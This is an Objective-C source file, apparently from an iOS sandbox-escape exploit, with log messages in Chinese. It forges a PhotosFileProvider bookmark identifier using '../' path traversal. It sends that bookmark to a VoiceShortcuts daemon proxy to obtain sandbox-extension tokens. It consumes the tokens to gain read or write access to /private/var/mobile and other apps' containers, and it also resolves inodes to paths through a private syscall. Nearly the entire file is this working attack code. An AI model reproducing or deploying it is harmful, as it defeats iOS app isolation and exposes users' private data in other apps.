    if (attempted) {
        BOOL ready = cachedBookmark != nil;
        if (outCarrier && ready) {
            outCarrier->bookmark = cachedBookmark;
            outCarrier->blob = cachedBlob;
            outCarrier->domain = cachedDomain;
        }
        if (!ready && outError) *outError = cachedError ?: @"没有可用的载体 bookmark";
        [lock unlock];
        return ready;
    }
    attempted = YES;

    NSMutableArray<NSString *> *candidates = [NSMutableArray array];
    NSArray<NSString *> *documents =
        NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (documents.firstObject) [candidates addObject:documents.firstObject];
    [candidates addObject:NSTemporaryDirectory()];
    [candidates addObject:NSHomeDirectory()];
    [candidates addObject:@"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs"];

    NSString *lastError = @"没有路径能产出带 FileProvider 标识的 bookmark";
    for (NSString *candidate in candidates) {
        NSError *bookmarkError = nil;
        NSData *bookmark = [[NSURL fileURLWithPath:candidate] bookmarkDataWithOptions:0
                                              includingResourceValuesForKeys:nil
                                                               relativeToURL:nil
                                                                       error:&bookmarkError];
        if (!bookmark.length) {
            lastError = [NSString stringWithFormat:@"%@：%@ %ld", candidate,
                         bookmarkError.domain ?: @"?", (long)bookmarkError.code];
            continue;
        }
        NSData *record = BMRecordFor(bookmark, 0x2070, NULL);
        if (!record.length) {
            lastError = [NSString stringWithFormat:@"%@：bookmark 里没有 FileProvider 标识", candidate];
            continue;
        }
        NSString *identifier = [[NSString alloc] initWithData:record encoding:NSUTF8StringEncoding];
        NSArray<NSString *> *parts = [identifier componentsSeparatedByString:@"/"];
        if (parts.count < 4 || !parts[1].length) {
            lastError = [NSString stringWithFormat:@"%@：FileProvider 标识格式不对", candidate];
            continue;
        }
        cachedBookmark = bookmark;
        cachedBlob = parts[1];
        cachedDomain = parts[3];
        L(@"载体 bookmark：%@（blob %lu 字节，domain %@）", candidate,
          (unsigned long)cachedBlob.length, cachedDomain);
        [lock unlock];
        if (outCarrier) {
            outCarrier->bookmark = cachedBookmark;
            outCarrier->blob = cachedBlob;
            outCarrier->domain = cachedDomain;
        }
        return YES;
    }
    cachedError = lastError;
    if (outError) *outError = lastError;
    [lock unlock];
    return NO;
}

#pragma mark - inode → path

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

NSString * _Nullable hd_path_for_inode(NSString *volume, uint64_t inode) {
    if (!volume.length || inode == 0) return nil;
    struct statfs filesystem;
    if (statfs(volume.fileSystemRepresentation, &filesystem) != 0) return nil;
    char buffer[4096];
    long length = syscall(SYS_fsgetpath, buffer, sizeof(buffer), &filesystem.f_fsid, inode);
    if (length <= 0) return nil;
    buffer[sizeof(buffer) - 1] = 0;
    return [NSString stringWithUTF8String:buffer];
}

NSString * _Nullable hd_carrier_identifier(void) {
    HDCarrier carrier = {0};
    if (!HDLoadCarrier(&carrier, NULL)) return nil;
    return FPIDMake(carrier.blob, @"com.apple.mobileslideshow.PhotosFileProvider",
                    @"", @"<item>");
}

#pragma mark - resolution

/// One synchronous `resolveBookmarkData:` round trip against the live proxy.
/// Returns the resolved URL path and the scope token the wrapper carried.
static BOOL HDResolve(NSData *bookmark, NSString **outPath, NSData **outScope,
                      NSString **outError, NSTimeInterval timeout) {
    if (!gProxy) {
        if (outError) *outError = @"没有连上 VoiceShortcuts";
        return NO;
    }
    __block NSString *path = nil;
    __block NSString *error = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bookmark completion:^(id wrapper, NSData *returned, NSError *resolveError) {
        if (wrapper) {
            @try {
                scope = [wrapper valueForKey:@"scope"];
                path = [[wrapper valueForKey:@"url"] path];
            } @catch (NSException *exception) {
                error = [NSString stringWithFormat:@"解析回执失败：%@", exception.reason];
            }
        }
        if (resolveError) {
            error = [NSString stringWithFormat:@"%@ %ld %@", resolveError.domain,
                     (long)resolveError.code, resolveError.localizedDescription ?: @""];
        }
        dispatch_semaphore_signal(semaphore);
    }];
    if (dispatch_semaphore_wait(semaphore, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outError) *outError = [NSString stringWithFormat:@"%.1f 秒内没有回执", timeout];
        return NO;
    }
    if (outPath) *outPath = path;
    if (outScope) *outScope = scope;
    if (outError) *outError = error;
    return scope.length > 0;
}

/// The token's own words: which class of extension the daemon minted.
static NSString *HDTokenClass(NSData *token) {
    NSString *text = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!text) {
        NSMutableString *sanitized = [NSMutableString string];
        const unsigned char *bytes = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++) {
            [sanitized appendFormat:@"%c", (bytes[i] >= 0x20 && bytes[i] < 0x7f) ? bytes[i] : '.'];
        }
        text = sanitized;
    }
    // read-write is checked first: "read" is a prefix of it.
    if ([text containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([text containsString:@"com.apple.app-sandbox.read"]) return @"read";
    if ([text containsString:@"com.apple.security.exception"]) return @"exception";
    return @"unknown";
}

static int64_t HDConsumeToken(NSData *token) {
    hd_consume_fn consume = HDConsume();
    if (!consume || !token.length) return -1;
    NSMutableData *terminated = [token mutableCopy];
    char nul = 0;
    [terminated appendBytes:&nul length:1];
    return consume((const char *)terminated.bytes);
}

#pragma mark - grant

static NSDictionary<NSString *, id> *HDGrantFail(NSString *stage, NSString *message,
                                                 NSString *path, NSDate *started) {
    L(@"授权失败（%@）：%@ — %@", stage, path, message);
    return @{ @"ok": @NO, @"stage": stage, @"path": path, @"route": @"",
              @"handle": @(-1), @"tokenClass": @"none", @"tokenBytes": @0,
              @"ms": @([[NSDate date] timeIntervalSinceDate:started] * 1000),
              @"error": message };
}

/// The item that climbs out of PhotosFileProvider's own tree to the target.
///
/// Measured depths from the provider's root: four `..` land on
/// `/private/var/mobile/Containers`, five on `/private/var/mobile`. Anything
/// under those two roots therefore has an item, and no `lstat` of the target is
/// needed — which is the whole point, since the app cannot see the target at
/// all before the grant.
static NSString *HDTraversalItem(NSString *canonicalPath) {
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *mobileRoot = @"/private/var/mobile";
    if ([canonicalPath isEqualToString:containersRoot]) {
        return @"../../../../";
    }
    if ([canonicalPath hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        return [@"../../../../" stringByAppendingString:
                [canonicalPath substringFromIndex:containersRoot.length + 1]];
    }
    if ([canonicalPath isEqualToString:mobileRoot]) {
        return @"../../../../../";
    }
    if ([canonicalPath hasPrefix:[mobileRoot stringByAppendingString:@"/"]]) {
        return [@"../../../../../" stringByAppendingString:
                [canonicalPath substringFromIndex:mobileRoot.length + 1]];
    }
    return nil;
}

NSDictionary<NSString *, id> *hd_grant(NSString *path) {
    NSDate *started = [NSDate date];
    NSString *canonical = NormalizedPrivatePath(path);

    // Reuse whatever the probe established — including a privileged connection,
    // if that is the option set that worked — instead of forcing a rebuild.
    NSDictionary<NSString *, id> *connected = Connect(gConnOptions);
    if (![connected[@"ok"] boolValue]) {
        return HDGrantFail(@"connect", connected[@"error"] ?: @"连接失败", canonical, started);
    }

    NSDictionary<NSString *, id> *before = StatPath(canonical);
    L(@"授权 %@（授权前 exists=%@ readable=%@ listable=%@）", canonical,
      before[@"exists"], before[@"readable"], before[@"listable"]);

    NSData *forged = nil;
    NSString *route = @"";
    NSString *blobUsed = @"";
    NSString *itemUsed = @"";

    NSString *traversal = HDTraversalItem(canonical);
    if (traversal) {
        HDCarrier carrier = {0};
        NSString *carrierError = nil;
        if (!HDLoadCarrier(&carrier, &carrierError)) {
            return HDGrantFail(@"carrier", carrierError ?: @"没有载体 bookmark", canonical, started);
        }
        NSString *identifier = FPIDMake(carrier.blob,
                                        @"com.apple.mobileslideshow.PhotosFileProvider",
                                        @"", traversal);
        NSString *forgeError = nil;
        forged = RebuildWithKey(carrier.bookmark, 0x2070,
                                [identifier dataUsingEncoding:NSUTF8StringEncoding],
                                0x0101, NO, &forgeError);
        if (!forged) {
            return HDGrantFail(@"forge", forgeError ?: @"bookmark 重打包失败", canonical, started);
        }
        route = @"photos-traversal";
        blobUsed = carrier.blob;
        itemUsed = traversal;
        L(@"伪造 PhotosFileProvider 标识：item=%@", traversal);
    } else {
        // Outside the two reachable roots the only route is a bookmark of the
        // target itself, which requires the app to be able to lstat it.
        if (![before[@"exists"] boolValue]) {
            return HDGrantFail(@"lstat",
                               [NSString stringWithFormat:@"目标不存在或不可见（errno %@）",
                                before[@"errnoValue"]],
                               canonical, started);
        }
        NSError *bookmarkError = nil;
        forged = [[NSURL fileURLWithPath:canonical] bookmarkDataWithOptions:0
                                            includingResourceValuesForKeys:nil
                                                             relativeToURL:nil
                                                                     error:&bookmarkError];
        if (!forged.length) {
            return HDGrantFail(@"bookmark",
                               [NSString stringWithFormat:@"%@ %ld", bookmarkError.domain ?: @"?",
                                (long)bookmarkError.code],
                               canonical, started);
        }
        route = @"direct-bookmark";
    }

    NSString *resolvedPath = nil;
    NSData *scope = nil;
    NSString *resolveError = nil;
    BOOL resolved = HDResolve(forged, &resolvedPath, &scope, &resolveError, 8);
    L(@"resolveBookmarkData → url=%@ scope=%lu 字节%@", resolvedPath ?: @"nil",
      (unsigned long)scope.length,
      resolveError.length ? [@" 错误=" stringByAppendingString:resolveError] : @"");

    if (!scope.length) {
        NSMutableDictionary *out = [@{ @"ok": @NO, @"stage": @"resolve", @"path": canonical,
                                       @"route": route, @"resolvedPath": resolvedPath ?: @"",
                                       @"handle": @(-1), @"tokenClass": @"none",
                                       @"tokenBytes": @0,
                                       @"ms": @([[NSDate date] timeIntervalSinceDate:started] * 1000) }
                                    mutableCopy];
        out[@"error"] = resolveError.length ? resolveError
            : (resolved ? @"回执里没有 scope" : @"解析没有回执");
        return out;
    }

    NSString *tokenClass = HDTokenClass(scope);
    int64_t handle = HDConsumeToken(scope);
    NSDictionary<NSString *, id> *after = StatPath(canonical);
    BOOL matched = resolvedPath
        ? [NormalizedPrivatePath(resolvedPath) isEqualToString:canonical]
        : NO;
    BOOL gained = (![before[@"listable"] boolValue] && [after[@"listable"] boolValue])
        || (![before[@"readable"] boolValue] && [after[@"readable"] boolValue]);
    L(@"consume → handle %lld（%@，%lu 字节）；urlMatches=%@ gained=%@",
      handle, tokenClass, (unsigned long)scope.length, matched ? @"YES" : @"NO",
      gained ? @"YES" : @"NO");

    BOOL usable = handle > 0 && (matched || [after[@"exists"] boolValue]);
    NSMutableDictionary *out = [@{
        @"ok": @(usable),
        @"stage": usable ? @"done" : @"consume",
        @"path": canonical,
        @"route": route,
        @"resolvedPath": resolvedPath ?: @"",
        @"urlMatches": @(matched),
        @"tokenClass": tokenClass,
        @"tokenBytes": @(scope.length),
        @"handle": @(handle),
        @"gainedAccess": @(gained),
        @"writable": after[@"writable"] ?: @NO,
        @"entries": after[@"entries"] ?: @(-1),
        @"before": before,
        @"after": after,
        @"blobBytes": @(blobUsed.length),
        @"item": itemUsed,
        @"ms": @([[NSDate date] timeIntervalSinceDate:started] * 1000),
    } mutableCopy];
    if (!usable) {
        out[@"error"] = handle > 0
            ? @"扩展已拿到，但目标路径与回执不一致"
            : [NSString stringWithFormat:@"sandbox_extension_consume 返回 %lld", handle];
    }
    return out;
}

NSDictionary<NSString *, id> *hd_release(int64_t handle) {
    if (handle <= 0) return @{ @"ok": @YES, @"released": @NO, @"handle": @(handle) };
    hd_release_fn release = HDRelease();
    if (!release) return @{ @"ok": @NO, @"released": @NO, @"handle": @(handle),
                            @"error": @"找不到 sandbox_extension_release" };
    int result = release(handle);
    return @{ @"ok": @(result == 0), @"released": @YES, @"handle": @(handle),
              @"result": @(result) };
}
